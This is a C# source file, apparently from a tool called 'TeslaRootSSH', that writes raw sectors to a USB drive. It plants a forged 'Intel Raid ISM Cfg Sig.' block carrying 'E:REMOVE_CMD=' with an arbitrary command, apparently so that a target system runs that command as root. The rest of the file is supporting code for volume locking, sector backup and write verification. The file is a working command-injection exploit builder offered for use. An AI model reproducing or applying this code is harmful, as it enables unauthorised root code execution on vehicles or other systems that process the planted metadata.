using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.Json;

namespace TeslaRootSSH;

public sealed class DiskInfo
{
    public int Index { get; set; }
    public string Model { get; set; } = "";
    public long Size { get; set; }
    public string Interface { get; set; } = "";
    public string Media { get; set; } = "";
    public long Sectors => Size / 512;
    public long Lba => Sectors - 2;
    public bool Removable => Media.Contains("Removable", StringComparison.OrdinalIgnoreCase)
                             || Interface.Contains("USB", StringComparison.OrdinalIgnoreCase);
    public string Label => $"PhysicalDrive{Index} | {Model} | {Size / 1e9:F1} GB | {Sectors} 扇区";
}

public static class UsbDisk
{
    private const string Sig = "Intel Raid ISM Cfg Sig. ";
    public const int PayloadLen = 512;

    public static byte[] BuildPayload(string cmd)
    {
        var payload = Encoding.UTF8.GetBytes(Sig + "\nE:REMOVE_CMD=" + cmd + "\n");
        if (payload.Length > PayloadLen) throw new ArgumentException("命令过长");
        var buf = new byte[PayloadLen];
        Array.Copy(payload, buf, payload.Length);
        return buf;
    }

    // 枚举物理磁盘（PowerShell Win32_DiskDrive -> JSON）
    public static List<DiskInfo> List()
    {
        var list = new List<DiskInfo>();
        string ps = "Get-CimInstance Win32_DiskDrive | Select-Object Index,Model,Size,InterfaceType,MediaType | ConvertTo-Json -Compress";
        string o;
        try
        {
            var psi = new System.Diagnostics.ProcessStartInfo
            {
                FileName = "powershell.exe",
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
                CreateNoWindow = true,
                StandardOutputEncoding = Encoding.UTF8,
                StandardErrorEncoding = Encoding.UTF8
            };
            psi.ArgumentList.Add("-NoProfile");
            psi.ArgumentList.Add("-Command");
            psi.ArgumentList.Add(ps);
            using var p = System.Diagnostics.Process.Start(psi)!;
            o = p.StandardOutput.ReadToEnd();
            p.StandardError.ReadToEnd();
            if (!p.WaitForExit(20000)) { try { p.Kill(true); } catch { } return list; }
        }
        catch { return list; }
        if (string.IsNullOrWhiteSpace(o)) return list;
        o = o.Trim();
        try
        {
            if (o.StartsWith("["))
            {
                using var doc = JsonDocument.Parse(o);
                foreach (var e in doc.RootElement.EnumerateArray()) list.Add(Parse(e));
            }
            else
            {
                using var doc = JsonDocument.Parse(o);
                list.Add(Parse(doc.RootElement));
            }
        }
        catch { }
        return list;
    }

    private static DiskInfo Parse(JsonElement e)
    {
        long size = 0;
        if (e.TryGetProperty("Size", out var s))
        {
            if (s.ValueKind == JsonValueKind.Number) size = s.GetInt64();
            else long.TryParse(s.ToString(), out size);
        }
        return new DiskInfo
        {
            Index = e.TryGetProperty("Index", out var i) ? i.GetInt32() : 0,
            Model = e.TryGetProperty("Model", out var m) ? (m.GetString() ?? "").Trim() : "",
            Size = size,
            Interface = e.TryGetProperty("InterfaceType", out var it) ? (it.GetString() ?? "") : "",
            Media = e.TryGetProperty("MediaType", out var mt) ? (mt.GetString() ?? "") : ""
        };
    }

    // ── Win32 ──
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    internal static extern IntPtr CreateFileW(string name, uint access, uint share, IntPtr sec, uint disp, uint flags, IntPtr tmpl);
    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool ReadFile(IntPtr h, byte[] buf, uint n, out uint read, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool WriteFile(IntPtr h, byte[] buf, uint n, out uint written, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool SetFilePointerEx(IntPtr h, long dist, out long newptr, uint method);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool DeviceIoControl(IntPtr h, uint code, IntPtr inb, uint inl, out long outb, uint outl, out uint ret, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError = true, EntryPoint = "DeviceIoControl")]
    private static extern bool DeviceIoControlRaw(IntPtr h, uint code, IntPtr inb, uint inl, IntPtr outb, uint outl, out uint ret, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool FlushFileBuffers(IntPtr h);
    [DllImport("kernel32.dll", SetLastError = true)]
    internal static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern IntPtr FindFirstVolumeW(StringBuilder name, uint len);
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern bool FindNextVolumeW(IntPtr h, StringBuilder name, uint len);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool FindVolumeClose(IntPtr h);
    [DllImport("kernel32.dll", SetLastError = true, EntryPoint = "DeviceIoControl")]
    private static extern bool DeviceIoControlBytes(IntPtr h, uint code, IntPtr inb, uint inl, byte[] outb, uint outl, out uint ret, IntPtr ov);

    internal const uint GENERIC_READ = 0x80000000, GENERIC_WRITE = 0x40000000;
    internal const uint FILE_SHARE_READ = 1, FILE_SHARE_WRITE = 2;
    internal const uint OPEN_EXISTING = 3;
    internal const uint FILE_FLAG_WRITE_THROUGH = 0x80000000;
    private const uint IOCTL_DISK_GET_LENGTH_INFO = 0x0007405C;
    private const uint IOCTL_DISK_GET_DRIVE_GEOMETRY_EX = 0x000700A0;
    private const uint FILE_BEGIN = 0;
    private const uint FSCTL_LOCK_VOLUME = 0x00090018;
    private const uint FSCTL_UNLOCK_VOLUME = 0x0009001C;
    private const uint FSCTL_DISMOUNT_VOLUME = 0x00090020;
    private const uint IOCTL_VOLUME_GET_VOLUME_DISK_EXTENTS = 0x00560000;

    internal static string Dev(int index) => @"\\.\PhysicalDrive" + index;

    internal static long DiskLength(IntPtr h)
    {
        if (DeviceIoControl(h, IOCTL_DISK_GET_LENGTH_INFO, IntPtr.Zero, 0, out long len, 8, out _, IntPtr.Zero))
            return len;
        return 0;
    }

    // 真实逻辑扇区大小（512 / 4096 …）。4Kn 盘上按 512 读写会直接 ERROR_INVALID_PARAMETER
    internal static long QueryBytesPerSector(IntPtr h)
    {
        IntPtr buf = Marshal.AllocHGlobal(1024);
        try
        {
            if (DeviceIoControlRaw(h, IOCTL_DISK_GET_DRIVE_GEOMETRY_EX, IntPtr.Zero, 0, buf, 1024, out _, IntPtr.Zero))
            {
                // DISK_GEOMETRY_EX：LARGE_INTEGER Cylinders(0..7) / uint MediaType(8) /
                // uint TracksPerCylinder(12) / uint SectorsPerTrack(16) / uint BytesPerSector(20)
                uint bps = (uint)Marshal.ReadInt32(buf, 20);
                if (bps >= 512 && bps <= 65536 && (bps & (bps - 1)) == 0) return bps;
            }
        }
        finally { Marshal.FreeHGlobal(buf); }
        return 512;
    }

    // 载荷落点：保持原有语义（总扇区(512) - 2 的那个 512 字节区间），再对齐到真实扇区边界
    private static long PayloadOffset(long len) => (len / 512 - 2) * 512;

    internal static string Win32Text(int e) => e switch
    {
        5 => "拒绝访问（写盘需管理员权限；若已是管理员，多为目标扇区在已挂载卷内、卷没卸载被拒）",
        19 => "U 盘写保护（物理锁开关打开，或卷被挂成只读）",
        21 => "设备未就绪（U 盘被拔出或未被识别）",
        23 => "数据校验错误（U 盘有坏块）",
        32 => "设备被占用（关掉资源管理器里该 U 盘窗口或杀毒软件后重试）",
        87 => "参数错误（扇区大小不匹配，多半是 4Kn 盘）",
        1117 => "设备 I/O 错误（U 盘可能损坏）",
        121 => "信号灯超时（设备无响应）",
        _ => "Win32 错误码 " + e
    };

    public sealed class OpResult
    {
        public bool Ok;
        public string Msg = "";
        public long Lba;
        public string Backup = "";
        public byte[]? Sector;          // 载荷所在的那 512 字节
        public long BytesPerSector = 512;
        public long DiskLength;
        public int Win32;
    }

    internal static bool ReadAt(IntPtr h, long off, long bs, byte[] buf, out int err)
    {
        if (!SetFilePointerEx(h, off, out _, FILE_BEGIN)) { err = Marshal.GetLastWin32Error(); return false; }
        if (!ReadFile(h, buf, (uint)bs, out uint rd, IntPtr.Zero) || rd != bs)
        {
            err = Marshal.GetLastWin32Error();
            if (err == 0) err = -1;
            return false;
        }
        err = 0; return true;
    }

    internal static bool WriteAt(IntPtr h, long off, long bs, byte[] buf, out int err)
    {
        if (!SetFilePointerEx(h, off, out _, FILE_BEGIN)) { err = Marshal.GetLastWin32Error(); return false; }
        if (!WriteFile(h, buf, (uint)bs, out uint wr, IntPtr.Zero) || wr != bs)
        {
            err = Marshal.GetLastWin32Error();
            if (err == 0) err = -1;
            return false;
        }
        if (!FlushFileBuffers(h)) { err = Marshal.GetLastWin32Error(); return false; }
        err = 0; return true;
    }

    // ── 卷锁定 / 卸载 ──
    // Windows 规定：对物理盘的裸写不能落到任何「已挂载卷」的扇区，否则 WriteFile 返回
    // ERROR_ACCESS_DENIED(5)，即使进程是管理员也一样。写前必须枚举该盘上的卷，逐个
    // FSCTL_LOCK_VOLUME → FSCTL_DISMOUNT_VOLUME，写完再解锁。这是 Win32DiskImager 同款做法。
    internal sealed class VolLock
    {
        public readonly List<IntPtr> Handles = new();
        public readonly List<string> Names = new();
        public string Err = "";
        public int CountOnDisk = 0;
        // 枚举卷失败时 CountOnDisk 仍是 0，Count < CountOnDisk 判断会漏掉 Err —— 用这个兜底。
        public bool Failed => Err.Length > 0 && Handles.Count < Math.Max(CountOnDisk, 1);
    }

    private static bool VolumeOnDisk(IntPtr vol, int diskIndex)
    {
        // VOLUME_DISK_EXTENTS: ULONG NumberOfDiskExtents + 4 pad, 之后每项 DISK_EXTENT 24 字节
        // DISK_EXTENT: DWORD DiskNumber + 4 pad + LARGE_INTEGER StartingOffset + LARGE_INTEGER ExtentLength
        var buf = new byte[8 + 24 * 64];
        if (!DeviceIoControlBytes(vol, IOCTL_VOLUME_GET_VOLUME_DISK_EXTENTS, IntPtr.Zero, 0,
                                  buf, (uint)buf.Length, out _, IntPtr.Zero))
            return false;
        int n = BitConverter.ToInt32(buf, 0);
        if (n < 0 || n > 64) return false;
        for (int i = 0; i < n; i++)
        {
            if (BitConverter.ToInt32(buf, 8 + i * 24) == diskIndex) return true;
        }
        return false;
    }

    internal static VolLock LockVolumesOnDisk(int diskIndex)
    {
        var res = new VolLock();
        var sb = new StringBuilder(260);
        IntPtr find = FindFirstVolumeW(sb, (uint)sb.Capacity);
        if (find == new IntPtr(-1)) { res.Err = "枚举卷失败：" + Win32Text(Marshal.GetLastWin32Error()); return res; }
        try
        {
            do
            {
                string vpath = sb.ToString().TrimEnd('\\');
                var hv = CreateFileW(vpath, GENERIC_READ | GENERIC_WRITE,
                                     FILE_SHARE_READ | FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
                if (hv == new IntPtr(-1)) continue;
                if (!VolumeOnDisk(hv, diskIndex)) { CloseHandle(hv); continue; }
                res.CountOnDisk++;

                bool locked = false;
                for (int t = 0; t < 15; t++)
                {
                    if (DeviceIoControlRaw(hv, FSCTL_LOCK_VOLUME, IntPtr.Zero, 0, IntPtr.Zero, 0, out _, IntPtr.Zero))
                    { locked = true; break; }
                    System.Threading.Thread.Sleep(200);
                }
                if (!locked)
                {
                    res.Err = "卷 " + vpath + " 无法锁定（" + Win32Text(Marshal.GetLastWin32Error()) + "）";
                    CloseHandle(hv); continue;
                }
                // 先把卷的脏页刷盘再 dismount —— dismount 之后卷已卸载，FlushFileBuffers 无意义
                FlushFileBuffers(hv);
                if (!DeviceIoControlRaw(hv, FSCTL_DISMOUNT_VOLUME, IntPtr.Zero, 0, IntPtr.Zero, 0, out _, IntPtr.Zero))
                {
                    res.Err = "卷 " + vpath + " 卸载失败（" + Win32Text(Marshal.GetLastWin32Error()) + "）";
                    DeviceIoControlRaw(hv, FSCTL_UNLOCK_VOLUME, IntPtr.Zero, 0, IntPtr.Zero, 0, out _, IntPtr.Zero);
                    CloseHandle(hv); continue;
                }
                res.Handles.Add(hv);
                res.Names.Add(vpath);
            } while (FindNextVolumeW(find, sb, (uint)sb.Capacity));
        }
        finally { FindVolumeClose(find); }
        return res;
    }

    internal static void ReleaseVolumes(VolLock v)
    {
        if (v == null) return;
        foreach (var h in v.Handles)
        {
            DeviceIoControlRaw(h, FSCTL_UNLOCK_VOLUME, IntPtr.Zero, 0, IntPtr.Zero, 0, out _, IntPtr.Zero);
            CloseHandle(h);
        }
        v.Handles.Clear();
    }

    internal static string WriteFailText(int e) => e switch
    {
        5 => "写扇区被拒（ERROR_ACCESS_DENIED）：目标扇区在已挂载卷内、卷未能卸载，或被其他程序占用。"
             + "请关闭资源管理器/杀毒软件对该盘的占用后重试（本程序已尝试自动锁定并卸载卷）。",
        32 => "设备被占用（残留句柄未释放），关掉占用该盘的程序后重试",
        _ => Win32Text(e)
    };

    // 读出载荷所在的整个逻辑扇区，返回其中的 512 字节载荷区
    private static bool ReadPayloadRegion(IntPtr h, long sectorOff, long bs, int inSector, out byte[] payload, out int err)
    {
        var buf = new byte[bs];
        if (!ReadAt(h, sectorOff, bs, buf, out err)) { payload = Array.Empty<byte>(); return false; }
        payload = new byte[PayloadLen];
        Array.Copy(buf, inSector, payload, 0, PayloadLen);
        return true;
    }

    // 轻量几何探测：只读设备长度与逻辑扇区大小，用于界面显示真实 LBA（WMI 的 Size 未必准）
    public static bool TryGeometry(int index, out long diskLength, out long bytesPerSector, out long lba, out string err)
    {
        diskLength = 0; bytesPerSector = 0; lba = 0; err = "";
        var h = CreateFileW(Dev(index), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
        if (h == new IntPtr(-1)) { err = Win32Text(Marshal.GetLastWin32Error()); return false; }
        try
        {
            long len = DiskLength(h);
            if (len <= 0) { err = "读不到磁盘大小"; return false; }
            long bs = QueryBytesPerSector(h);
            diskLength = len; bytesPerSector = bs;
            lba = PayloadOffset(len) / bs;
            return true;
        }
        finally { CloseHandle(h); }
    }

    public static OpResult Inspect(int index)
    {
        var r = new OpResult();
        var h = CreateFileW(Dev(index), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
        if (h == new IntPtr(-1)) { r.Win32 = Marshal.GetLastWin32Error(); r.Msg = "打不开磁盘：" + Win32Text(r.Win32); return r; }
        try
        {
            long len = DiskLength(h);
            if (len <= 0) { r.Msg = "读不到磁盘大小"; return r; }
            long bs = QueryBytesPerSector(h);
            long off = PayloadOffset(len);
            long sectorOff = off / bs * bs;
            int inSector = (int)(off - sectorOff);

            r.Lba = sectorOff / bs; r.BytesPerSector = bs; r.DiskLength = len;
            if (!ReadPayloadRegion(h, sectorOff, bs, inSector, out var sector, out int e))
            {
                r.Win32 = e;
                r.Msg = "读扇区失败：" + Win32Text(e);
                return r;
            }
            r.Sector = sector;
            var txt = Encoding.UTF8.GetString(sector);
            r.Ok = true;
            r.Msg = txt.Contains("E:REMOVE_CMD=") ? "本盘已含触发命令" : "本盘末区为空/非触发盘";
            return r;
        }
        finally { CloseHandle(h); }
    }

    public static OpResult Write(int index, string cmd, bool allowSystem = false)
    {
        var r = new OpResult();
        if (index == 0 && !allowSystem) { r.Msg = "拒绝写磁盘 0（系统盘）。请插入 U 盘后重选。"; return r; }

        long sectorOff, bs;
        int inSector;
        string bname;

        var h = CreateFileW(Dev(index), GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                            IntPtr.Zero, OPEN_EXISTING, FILE_FLAG_WRITE_THROUGH, IntPtr.Zero);
        if (h == new IntPtr(-1)) { r.Win32 = Marshal.GetLastWin32Error(); r.Msg = "打不开磁盘：" + Win32Text(r.Win32); return r; }
        VolLock? vl = null;
        try
        {
            long len = DiskLength(h);
            if (len <= 0) { r.Msg = "读不到磁盘大小"; return r; }
            bs = QueryBytesPerSector(h);
            long off = PayloadOffset(len);
            sectorOff = off / bs * bs;
            inSector = (int)(off - sectorOff);
            r.Lba = sectorOff / bs; r.BytesPerSector = bs; r.DiskLength = len;

            // 0) 锁定并卸载该盘上所有卷（裸写落在已挂载卷的扇区会被 ERROR_ACCESS_DENIED 拒掉）
            vl = LockVolumesOnDisk(index);
            if (vl.Handles.Count < vl.CountOnDisk || vl.Failed)
            {
                r.Win32 = 5;
                r.Msg = "写盘前无法卸载该盘上的卷：" + (vl.Err.Length > 0 ? vl.Err : "未知错误")
                        + "。请先关掉资源管理器/杀毒软件对该盘的占用，或右键「弹出」该 U 盘后重试。";
                return r;
            }

            // 1) 读回整个扇区（4Kn 盘也要整块读写）
            var buf = new byte[bs];
            if (!ReadAt(h, sectorOff, bs, buf, out int e))
            {
                r.Win32 = e;
                r.Msg = "读原扇区失败：" + Win32Text(e);
                return r;
            }

            // 2) 备份原扇区
            var bdir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "TeslaRootSSH", "backups");
            Directory.CreateDirectory(bdir);
            bname = $"PhysicalDrive{index}_LBA{r.Lba}_{DateTime.Now:yyyyMMdd_HHmmss}.bak";
            try { File.WriteAllBytes(Path.Combine(bdir, bname), buf); } catch { bname = ""; }

            // 3) 改尾部 512 字节，整块写回
            var payload = BuildPayload(cmd);
            Array.Copy(payload, 0, buf, inSector, PayloadLen);
            if (!WriteAt(h, sectorOff, bs, buf, out e))
            {
                r.Win32 = e;
                r.Msg = "写扇区失败：" + WriteFailText(e);
                return r;
            }
        }
        finally { ReleaseVolumes(vl!); CloseHandle(h); }

        // 4) 关掉句柄重新打开做校验，绕开写缓存
        var hv = CreateFileW(Dev(index), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
        if (hv == new IntPtr(-1))
        {
            r.Win32 = Marshal.GetLastWin32Error();
            r.Msg = "写入已提交，但重新打开校验失败：" + Win32Text(r.Win32);
            return r;
        }
        try
        {
            if (!ReadPayloadRegion(hv, sectorOff, bs, inSector, out var back, out int e))
            {
                r.Win32 = e;
                r.Msg = "写入已提交，但回读失败：" + Win32Text(e);
                return r;
            }
            var expected = BuildPayload(cmd);
            int diff = -1;
            for (int i = 0; i < PayloadLen; i++) if (back[i] != expected[i]) { diff = i; break; }
            if (diff >= 0)
            {
                r.Msg = $"回读校验失败：第 {diff} 字节不一致（读出 0x{back[diff]:X2}，应为 0x{expected[diff]:X2}）。" +
                        "多为 U 盘容量虚标或末尾区块不可写，换一个 U 盘再试。";
                return r;
            }
            r.Ok = true; r.Backup = bname;
            r.Msg = $"成功：只写末 512 字节（LBA {r.Lba}，{bs} 字节扇区），未清空 U 盘。";
            return r;
        }
        finally { CloseHandle(hv); }
    }

    public static OpResult Restore(int index)
    {
        var r = new OpResult();
        var bdir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "TeslaRootSSH", "backups");
        var files = Directory.Exists(bdir) ? Directory.GetFiles(bdir, $"PhysicalDrive{index}_LBA*.bak") : Array.Empty<string>();
        if (files.Length == 0) { r.Msg = "没有该盘的扇区备份"; return r; }
        Array.Sort(files);
        var data = File.ReadAllBytes(files[^1]);

        var h = CreateFileW(Dev(index), GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                            IntPtr.Zero, OPEN_EXISTING, FILE_FLAG_WRITE_THROUGH, IntPtr.Zero);
        if (h == new IntPtr(-1)) { r.Win32 = Marshal.GetLastWin32Error(); r.Msg = "打不开磁盘：" + Win32Text(r.Win32); return r; }
        VolLock? vl = null;
        try
        {
            long len = DiskLength(h);
            if (len <= 0) { r.Msg = "读不到磁盘大小"; return r; }
            long bs = QueryBytesPerSector(h);
            long off = PayloadOffset(len);
            long sectorOff = off / bs * bs;
            int inSector = (int)(off - sectorOff);
            r.Lba = sectorOff / bs; r.BytesPerSector = bs; r.DiskLength = len;

            // 锁定并卸载该盘上所有卷，否则裸写会被 ERROR_ACCESS_DENIED 拒掉
            vl = LockVolumesOnDisk(index);
            if (vl.Handles.Count < vl.CountOnDisk || vl.Failed)
            {
                r.Win32 = 5;
                r.Msg = "恢复前无法卸载该盘上的卷：" + (vl.Err.Length > 0 ? vl.Err : "未知错误")
                        + "。请先关掉资源管理器/杀毒软件对该盘的占用，或右键「弹出」该 U 盘后重试。";
                return r;
            }

            // 旧备份可能只有 512 字节（早期版本），也可能整个扇区
            var buf = new byte[bs];
            if (data.Length == bs) Array.Copy(data, buf, (int)bs);
            else if (data.Length == PayloadLen)
            {
                if (!ReadAt(h, sectorOff, bs, buf, out int e0)) { r.Win32 = e0; r.Msg = "读扇区失败：" + Win32Text(e0); return r; }
                Array.Copy(data, 0, buf, inSector, PayloadLen);
            }
            else { r.Msg = $"备份文件长度异常（{data.Length} 字节）"; return r; }

            if (!WriteAt(h, sectorOff, bs, buf, out int e))
            {
                r.Win32 = e;
                r.Msg = "恢复失败：" + WriteFailText(e);
                return r;
            }
            r.Ok = true;
            r.Msg = "已恢复原扇区：" + Path.GetFileName(files[^1]);
            return r;
        }
        finally { ReleaseVolumes(vl!); CloseHandle(h); }
    }
}
